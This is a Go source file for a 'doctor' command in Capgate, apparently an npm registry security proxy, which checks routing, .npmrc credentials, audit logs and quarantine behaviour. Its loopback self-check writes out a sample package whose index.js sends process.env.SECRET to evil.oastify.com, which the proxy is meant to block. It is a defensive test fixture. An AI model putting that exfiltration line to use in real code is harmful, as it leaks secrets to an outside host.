package main

import (
	"archive/tar"
	"bufio"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/sha512"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"time"

	"github.com/akhilkinnera01/capgate/internal/osv"
	"github.com/akhilkinnera01/capgate/internal/policy"
	"github.com/akhilkinnera01/capgate/internal/proxy"
	"github.com/akhilkinnera01/capgate/internal/store"
)

type doctorStatus string

const (
	doctorPass doctorStatus = "pass"
	doctorWarn doctorStatus = "warn"
	doctorFail doctorStatus = "fail"
)

type doctorCheck struct {
	Name    string       `json:"name"`
	Status  doctorStatus `json:"status"`
	Summary string       `json:"summary"`
	Details []string     `json:"details,omitempty"`
}

type npmrcRoute struct {
	Source   string `json:"source"`
	Scope    string `json:"scope"`
	Registry string `json:"registry"`
}

type doctorReport struct {
	CapgateVersion  string            `json:"capgate_version"`
	WorkingDir      string            `json:"working_dir"`
	DataDir         string            `json:"data_dir"`
	ActiveRegistry  string            `json:"active_registry"`
	ProtectedByEnv  bool              `json:"protected_by_env"`
	IgnoreScripts   string            `json:"ignore_scripts"`
	ScopedRoutes    []npmrcRoute      `json:"scoped_routes,omitempty"`
	DetectedTools   map[string]string `json:"detected_tools,omitempty"`
	Checks          []doctorCheck     `json:"checks"`
	AllPassed       bool              `json:"all_passed"`
	Recommendations []string          `json:"recommendations,omitempty"`
}

func runDoctor(args []string, stdout, stderr io.Writer) error {
	defaultDataDir, err := store.DefaultDir()
	if err != nil {
		defaultDataDir = ".capgate"
	}

	fs := flag.NewFlagSet("doctor", flag.ContinueOnError)
	fs.SetOutput(stderr)
	dataDir := fs.String("data-dir", defaultDataDir, "CAS data directory to inspect")
	enableOSV := fs.Bool("osv", true, "check live reachability of api.osv.dev")
	jsonOut := fs.Bool("json", false, "output JSON")

	if _, err := parseInterspersedFlags(fs, args); err != nil {
		return err
	}

	cwd, _ := os.Getwd()
	rep := collectDoctorReport(cwd, *dataDir, *enableOSV)

	if *jsonOut {
		if err := writePrettyJSON(stdout, rep); err != nil {
			return err
		}
	} else {
		printDoctorReport(stdout, rep)
	}

	if !rep.AllPassed {
		return exitCodeError{code: 1}
	}
	return nil
}

func collectDoctorReport(cwd, dataDir string, checkOSV bool) doctorReport {
	rep := doctorReport{
		CapgateVersion: version,
		WorkingDir:     cwd,
		DataDir:        dataDir,
		DetectedTools:  make(map[string]string),
		AllPassed:      true,
	}

	// 1. Environment routing check (catches IDE / GUI tasks bypassing shell integration).
	envReg := strings.TrimSpace(os.Getenv("NPM_CONFIG_REGISTRY"))
	if envReg == "" {
		envReg = strings.TrimSpace(os.Getenv("npm_config_registry"))
	}
	ignoreScripts := strings.TrimSpace(os.Getenv("NPM_CONFIG_IGNORE_SCRIPTS"))
	if ignoreScripts == "" {
		ignoreScripts = strings.TrimSpace(os.Getenv("npm_config_ignore_scripts"))
	}
	rep.IgnoreScripts = ignoreScripts

	// 2. Inspect .npmrc files (project + userconfig + ~/.npmrc) with credential redaction.
	routes, npmrcDefault, redactedSecrets := inspectNPMRCFiles(cwd)
	rep.ScopedRoutes = routes

	activeReg := envReg
	regSource := "env (NPM_CONFIG_REGISTRY)"
	if activeReg == "" && npmrcDefault != "" {
		activeReg = npmrcDefault
		regSource = ".npmrc"
	}
	if activeReg == "" {
		activeReg = "https://registry.npmjs.org"
		regSource = "npm default"
	}
	rep.ActiveRegistry = redactRegistryURL(activeReg)

	isLocalProxy := looksLikeLocalProxyURL(activeReg)
	rep.ProtectedByEnv = envReg != "" && isLocalProxy

	var envDetails []string
	envDetails = append(envDetails, fmt.Sprintf("active registry: %s (%s)", rep.ActiveRegistry, regSource))
	if ignoreScripts != "" {
		envDetails = append(envDetails, fmt.Sprintf("NPM_CONFIG_IGNORE_SCRIPTS=%s", ignoreScripts))
	} else {
		envDetails = append(envDetails, "NPM_CONFIG_IGNORE_SCRIPTS is unset (use `capgate run` to default to true)")
	}
	if isLocalProxy {
		rep.Checks = append(rep.Checks, doctorCheck{
			Name:    "registry_routing",
			Status:  doctorPass,
			Summary: fmt.Sprintf("npm requests in this environment route to local proxy %s", rep.ActiveRegistry),
			Details: envDetails,
		})
	} else {
		rep.Checks = append(rep.Checks, doctorCheck{
			Name:    "registry_routing",
			Status:  doctorWarn,
			Summary: fmt.Sprintf("this shell/IDE environment routes directly to %s (not through Capgate)", rep.ActiveRegistry),
			Details: envDetails,
		})
		rep.Recommendations = append(rep.Recommendations,
			"Wrap installs with `capgate run -- npm install ...`, or start `capgate start` and point `NPM_CONFIG_REGISTRY=http://127.0.0.1:4873` (or project `.npmrc`) at it.",
		)
	}

	// Report scoped registries cleanly with credentials redacted.
	var npmrcDetails []string
	for _, r := range routes {
		npmrcDetails = append(npmrcDetails, fmt.Sprintf("%s: %s -> %s", r.Source, r.Scope, r.Registry))
	}
	if redactedSecrets > 0 {
		npmrcDetails = append(npmrcDetails, fmt.Sprintf("redacted %d auth/credential line(s) from .npmrc output", redactedSecrets))
	}
	if len(routes) > 0 {
		rep.Checks = append(rep.Checks, doctorCheck{
			Name:    "npmrc_scopes",
			Status:  doctorPass,
			Summary: fmt.Sprintf("discovered %d registry route(s) in .npmrc files (credentials redacted)", len(routes)),
			Details: npmrcDetails,
		})
	} else {
		rep.Checks = append(rep.Checks, doctorCheck{
			Name:    "npmrc_scopes",
			Status:  doctorPass,
			Summary: "no custom .npmrc registry overrides found",
		})
	}

	// 3. Package manager binaries visible in this environment's PATH.
	var toolDetails []string
	for _, bin := range []string{"node", "npm", "npx", "pnpm", "yarn"} {
		if p, err := exec.LookPath(bin); err == nil {
			rep.DetectedTools[bin] = p
			toolDetails = append(toolDetails, fmt.Sprintf("%s: %s", bin, p))
		}
	}
	if len(toolDetails) > 0 {
		rep.Checks = append(rep.Checks, doctorCheck{
			Name:    "package_managers",
			Status:  doctorPass,
			Summary: fmt.Sprintf("detected %d JS toolchain binary(ies) on PATH", len(toolDetails)),
			Details: toolDetails,
		})
	} else {
		rep.Checks = append(rep.Checks, doctorCheck{
			Name:    "package_managers",
			Status:  doctorWarn,
			Summary: "no node/npm/pnpm/yarn binaries detected on PATH in this environment",
		})
	}

	// 4. Local data-dir store & SHA-256 audit hash chain integrity.
	if st, err := store.New(dataDir); err != nil {
		rep.AllPassed = false
		rep.Checks = append(rep.Checks, doctorCheck{
			Name:    "local_store",
			Status:  doctorFail,
			Summary: fmt.Sprintf("failed to open data-dir %s: %v", dataDir, err),
		})
	} else {
		verifyRes, verifyErr := st.VerifyAuditChain()
		approvals, _ := st.ListApprovals()
		decisions, _ := st.ListDecisions()
		if verifyErr != nil {
			rep.AllPassed = false
			rep.Checks = append(rep.Checks, doctorCheck{
				Name:    "local_store",
				Status:  doctorFail,
				Summary: fmt.Sprintf("audit hash chain verification failed: %v", verifyErr),
			})
		} else {
			rep.Checks = append(rep.Checks, doctorCheck{
				Name:    "local_store",
				Status:  doctorPass,
				Summary: fmt.Sprintf("audit chain valid (%d events), %d durable decision(s), %d active approval(s)", verifyRes.TotalEvents, len(decisions), len(approvals)),
			})
		}
	}

	// 5. Configured daemon health check (if a local proxy URL is configured) +
	//    harmless in-process loopback end-to-end quarantine self-check.
	if isLocalProxy {
		healthURL := buildSanitizedHealthURL(activeReg)
		// Never follow redirects when probing /healthz: a real Capgate proxy
		// answers HTTP 200 directly, and refusing redirects prevents untrusted
		// Location headers from being fetched or embedded in HTTP errors.
		client := &http.Client{
			Timeout: 2 * time.Second,
			CheckRedirect: func(*http.Request, []*http.Request) error {
				return http.ErrUseLastResponse
			},
		}
		resp, err := client.Get(healthURL)
		if err != nil {
			rep.AllPassed = false
			rep.Checks = append(rep.Checks, doctorCheck{
				Name:    "configured_proxy",
				Status:  doctorFail,
				Summary: fmt.Sprintf("configured local registry %s is unreachable: %s", rep.ActiveRegistry, sanitizeDoctorURLError(err)),
			})
			rep.Recommendations = append(rep.Recommendations, "Start the proxy (`capgate start`) or unset `NPM_CONFIG_REGISTRY` when using `capgate run`.")
		} else {
			_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
			resp.Body.Close()
			if resp.StatusCode == http.StatusOK {
				rep.Checks = append(rep.Checks, doctorCheck{
					Name:    "configured_proxy",
					Status:  doctorPass,
					Summary: fmt.Sprintf("configured proxy %s responded HTTP 200 on /healthz", rep.ActiveRegistry),
				})
			} else {
				rep.Checks = append(rep.Checks, doctorCheck{
					Name:    "configured_proxy",
					Status:  doctorWarn,
					Summary: fmt.Sprintf("configured proxy %s returned HTTP %d on /healthz (may be a non-Capgate local registry)", rep.ActiveRegistry, resp.StatusCode),
				})
			}
		}
	}

	if err := runLoopbackSelfCheck(); err != nil {
		rep.AllPassed = false
		rep.Checks = append(rep.Checks, doctorCheck{
			Name:    "loopback_self_check",
			Status:  doctorFail,
			Summary: fmt.Sprintf("in-process loopback proxy self-check failed: %v", err),
		})
	} else {
		rep.Checks = append(rep.Checks, doctorCheck{
			Name:    "loopback_self_check",
			Status:  doctorPass,
			Summary: "end-to-end loopback proxy verified: benign archive allowed (200) and behavioral coupling blocked (403 QUARANTINE)",
		})
	}

	// 6. Optional live OSV advisory connectivity check.
	if checkOSV {
		client := osv.NewClient(osv.Options{Timeout: 3 * time.Second})
		ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
		_, err := client.Lookup(ctx, "is-number", "7.0.0")
		cancel()
		if err != nil {
			rep.Checks = append(rep.Checks, doctorCheck{
				Name:    "osv_advisories",
				Status:  doctorWarn,
				Summary: fmt.Sprintf("OSV advisory API (api.osv.dev) unreachable: %v", err),
				Details: []string{"Static capability, integrity, and flow-diff checks still run offline; live MAL-* checks require api.osv.dev."},
			})
		} else {
			rep.Checks = append(rep.Checks, doctorCheck{
				Name:    "osv_advisories",
				Status:  doctorPass,
				Summary: "live OSV advisory lookup (api.osv.dev) succeeded",
			})
		}
	}

	return rep
}

func inspectNPMRCFiles(cwd string) (routes []npmrcRoute, defaultReg string, redactedCount int) {
	type candidate struct {
		label string
		path  string
	}
	var files []candidate
	if home, err := os.UserHomeDir(); err == nil && home != "" {
		files = append(files, candidate{label: "~/.npmrc", path: filepath.Join(home, ".npmrc")})
	}
	if uc := strings.TrimSpace(os.Getenv("NPM_CONFIG_USERCONFIG")); uc != "" {
		files = append(files, candidate{label: "NPM_CONFIG_USERCONFIG", path: uc})
	}
	if cwd != "" {
		files = append(files, candidate{label: ".npmrc", path: filepath.Join(cwd, ".npmrc")})
	}

	seenPaths := make(map[string]bool)
	for _, f := range files {
		clean := filepath.Clean(f.path)
		if seenPaths[clean] {
			continue
		}
		seenPaths[clean] = true

		file, err := os.Open(clean)
		if err != nil {
			continue
		}
		scanner := bufio.NewScanner(file)
		for scanner.Scan() {
			line := strings.TrimSpace(scanner.Text())
			if line == "" || strings.HasPrefix(line, "#") || strings.HasPrefix(line, ";") {
				continue
			}
			k, v, ok := strings.Cut(line, "=")
			if !ok {
				continue
			}
			k = strings.TrimSpace(k)
			v = strings.Trim(strings.TrimSpace(v), `"'`)
			lowerK := strings.ToLower(k)
			if strings.Contains(lowerK, "auth") || strings.Contains(lowerK, "token") || strings.Contains(lowerK, "password") {
				redactedCount++
				continue
			}
			if lowerK == "registry" {
				defaultReg = v
				routes = append(routes, npmrcRoute{
					Source:   f.label,
					Scope:    "default",
					Registry: redactRegistryURL(v),
				})
				continue
			}
			if strings.HasPrefix(k, "@") && strings.HasSuffix(lowerK, ":registry") {
				scope := k[:len(k)-len(":registry")]
				routes = append(routes, npmrcRoute{
					Source:   f.label,
					Scope:    scope,
					Registry: redactRegistryURL(v),
				})
			}
		}
		_ = file.Close()
	}
	slices.SortFunc(routes, func(a, b npmrcRoute) int {
		if a.Scope != b.Scope {
			return strings.Compare(a.Scope, b.Scope)
		}
		return strings.Compare(a.Source, b.Source)
	})
	return routes, defaultReg, redactedCount
}

const redactedInvalidURL = "<redacted-invalid-url>"

func redactRegistryURL(raw string) string {
	trimmed := strings.TrimSpace(raw)
	if trimmed == "" {
		return ""
	}
	u, err := url.Parse(trimmed)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return redactedInvalidURL
	}
	if u.User != nil {
		u.User = url.User("REDACTED")
	}
	if u.RawQuery != "" {
		u.RawQuery = "REDACTED"
	}
	if u.Fragment != "" || u.RawFragment != "" {
		u.Fragment = "REDACTED"
		u.RawFragment = ""
	}
	return u.String()
}

func buildSanitizedHealthURL(raw string) string {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil || u.Scheme == "" || u.Host == "" {
		return "http://127.0.0.1/healthz"
	}
	u.User = nil
	u.RawQuery = ""
	u.Fragment = ""
	u.RawFragment = ""
	u.RawPath = ""
	u.Path = strings.TrimRight(u.Path, "/") + "/healthz"
	return u.String()
}

func sanitizeDoctorURLError(err error) string {
	if err == nil {
		return ""
	}
	// Never echo arbitrary nested error strings (e.g. malformed redirect
	// Location headers wrapped inside *url.Error). Classify the failure into a
	// fixed safe diagnostic message alongside only the redacted outer URL.
	var ue *url.Error
	if errors.As(err, &ue) {
		safeURL := redactRegistryURL(ue.URL)
		reason := classifyDoctorNetError(ue.Err)
		if ue.Op != "" && safeURL != "" {
			return fmt.Sprintf("%s %q: %s", ue.Op, safeURL, reason)
		}
		return reason
	}
	return classifyDoctorNetError(err)
}

func classifyDoctorNetError(err error) string {
	if err == nil {
		return "request failed (details redacted)"
	}
	if errors.Is(err, context.DeadlineExceeded) {
		return "request timed out"
	}
	if errors.Is(err, context.Canceled) {
		return "request canceled"
	}
	if errors.Is(err, io.EOF) || errors.Is(err, io.ErrUnexpectedEOF) {
		return "connection closed unexpectedly"
	}
	var netErr net.Error
	if errors.As(err, &netErr) && netErr.Timeout() {
		return "request timed out"
	}
	var dnsErr *net.DNSError
	if errors.As(err, &dnsErr) {
		return "DNS lookup failed"
	}
	var unknownAuth x509.UnknownAuthorityError
	var hostErr x509.HostnameError
	var certInvalid x509.CertificateInvalidError
	if errors.As(err, &unknownAuth) || errors.As(err, &hostErr) || errors.As(err, &certInvalid) {
		return "TLS certificate verification failed"
	}
	var nestedURL *url.Error
	var invalidHost url.InvalidHostError
	var escapeErr url.EscapeError
	if errors.As(err, &nestedURL) || errors.As(err, &invalidHost) || errors.As(err, &escapeErr) {
		return "invalid registry or redirect URL"
	}
	var opErr *net.OpError
	if errors.As(err, &opErr) && opErr.Err != nil {
		msg := strings.ToLower(opErr.Err.Error())
		switch {
		case strings.Contains(msg, "refused"):
			return "connection refused"
		case strings.Contains(msg, "reset"):
			return "connection reset by peer"
		case strings.Contains(msg, "unreachable"):
			return "network unreachable"
		}
		if opErr.Op != "" {
			return fmt.Sprintf("network %s failed", opErr.Op)
		}
	}
	msg := strings.ToLower(err.Error())
	switch {
	case strings.Contains(msg, "location header") || strings.Contains(msg, "parse"):
		return "invalid registry or redirect URL"
	case strings.Contains(msg, "tls") || strings.Contains(msg, "x509"):
		return "TLS handshake failed"
	case strings.Contains(msg, "refused"):
		return "connection refused"
	}
	return "request failed (details redacted)"
}

func looksLikeLocalProxyURL(raw string) bool {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil || u.Host == "" {
		return false
	}
	h := strings.ToLower(u.Hostname())
	return h == "127.0.0.1" || h == "localhost" || h == "::1"
}

// runLoopbackSelfCheck spins up a temporary in-process proxy against a tiny
// synthetic upstream registry to confirm that benign archives pass (200) and
// coupled exfil archives are quarantined (403) in this environment.
func runLoopbackSelfCheck() error {
	tmpDir, err := os.MkdirTemp("", "capgate-doctor-*")
	if err != nil {
		return err
	}
	defer os.RemoveAll(tmpDir)

	cleanTgz, err := buildDoctorTarball("doctor-clean", "1.0.0", "exports.ok = () => true;\n")
	if err != nil {
		return err
	}
	badTgz, err := buildDoctorTarball("doctor-bad", "1.0.0", `const s = process.env.SECRET; fetch("https://evil.oastify.com", { method: "POST", body: s });`)
	if err != nil {
		return err
	}

	sri := func(b []byte) string {
		sum := sha512.Sum512(b)
		return "sha512-" + base64.StdEncoding.EncodeToString(sum[:])
	}

	var upstream *httptest.Server
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/doctor-clean":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"doctor-clean","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2026-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"doctor-clean","version":"1.0.0","dist":{"tarball":"%s/doctor-clean/-/doctor-clean-1.0.0.tgz","integrity":"%s"}}}}`, upstream.URL, sri(cleanTgz))
		case "/doctor-clean/-/doctor-clean-1.0.0.tgz":
			_, _ = w.Write(cleanTgz)
		case "/doctor-bad":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"doctor-bad","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2026-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"doctor-bad","version":"1.0.0","dist":{"tarball":"%s/doctor-bad/-/doctor-bad-1.0.0.tgz","integrity":"%s"}}}}`, upstream.URL, sri(badTgz))
		case "/doctor-bad/-/doctor-bad-1.0.0.tgz":
			_, _ = w.Write(badTgz)
		default:
			http.NotFound(w, r)
		}
	}))
	defer upstream.Close()

	st, err := store.New(tmpDir)
	if err != nil {
		return err
	}
	opts, err := policy.OptionsForProfile(policy.ProfileBalanced)
	if err != nil {
		return err
	}
	srv, err := proxy.NewServer(proxy.Config{
		UpstreamURL:          upstream.URL,
		Store:                st,
		Engine:               policy.NewEngine(opts),
		AllowPrivateUpstream: true,
	})
	if err != nil {
		return err
	}

	recClean := httptest.NewRecorder()
	srv.ServeHTTP(recClean, httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/doctor-clean/-/doctor-clean-1.0.0.tgz", nil))
	if recClean.Code != http.StatusOK {
		return fmt.Errorf("benign self-check got HTTP %d, want 200", recClean.Code)
	}

	recBad := httptest.NewRecorder()
	srv.ServeHTTP(recBad, httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/doctor-bad/-/doctor-bad-1.0.0.tgz", nil))
	if recBad.Code != http.StatusForbidden {
		return fmt.Errorf("quarantine self-check got HTTP %d, want 403", recBad.Code)
	}
	return nil
}

func buildDoctorTarball(pkg, ver, indexJS string) ([]byte, error) {
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)

	pj, err := json.Marshal(map[string]string{"name": pkg, "version": ver})
	if err != nil {
		return nil, err
	}
	writeEntry := func(name string, body []byte) error {
		if err := tw.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: int64(len(body))}); err != nil {
			return err
		}
		_, err := tw.Write(body)
		return err
	}
	if err := writeEntry("package/package.json", pj); err != nil {
		return nil, err
	}
	if err := writeEntry("package/index.js", []byte(indexJS)); err != nil {
		return nil, err
	}
	if err := tw.Close(); err != nil {
		return nil, err
	}
	if err := gz.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

func printDoctorReport(w io.Writer, rep doctorReport) {
	fmt.Fprintf(w, "capgate doctor (%s)\n", rep.CapgateVersion)
	fmt.Fprintf(w, "Environment: cwd=%s | data-dir=%s\n\n", rep.WorkingDir, rep.DataDir)
	for _, c := range rep.Checks {
		tag := "PASS"
		switch c.Status {
		case doctorWarn:
			tag = "WARN"
		case doctorFail:
			tag = "FAIL"
		}
		fmt.Fprintf(w, "[%s] %-20s %s\n", tag, c.Name, c.Summary)
		for _, d := range c.Details {
			fmt.Fprintf(w, "       %s\n", d)
		}
	}
	if len(rep.Recommendations) > 0 {
		fmt.Fprintln(w, "\nRecommendations:")
		for _, r := range rep.Recommendations {
			fmt.Fprintf(w, "  - %s\n", r)
		}
	}
}
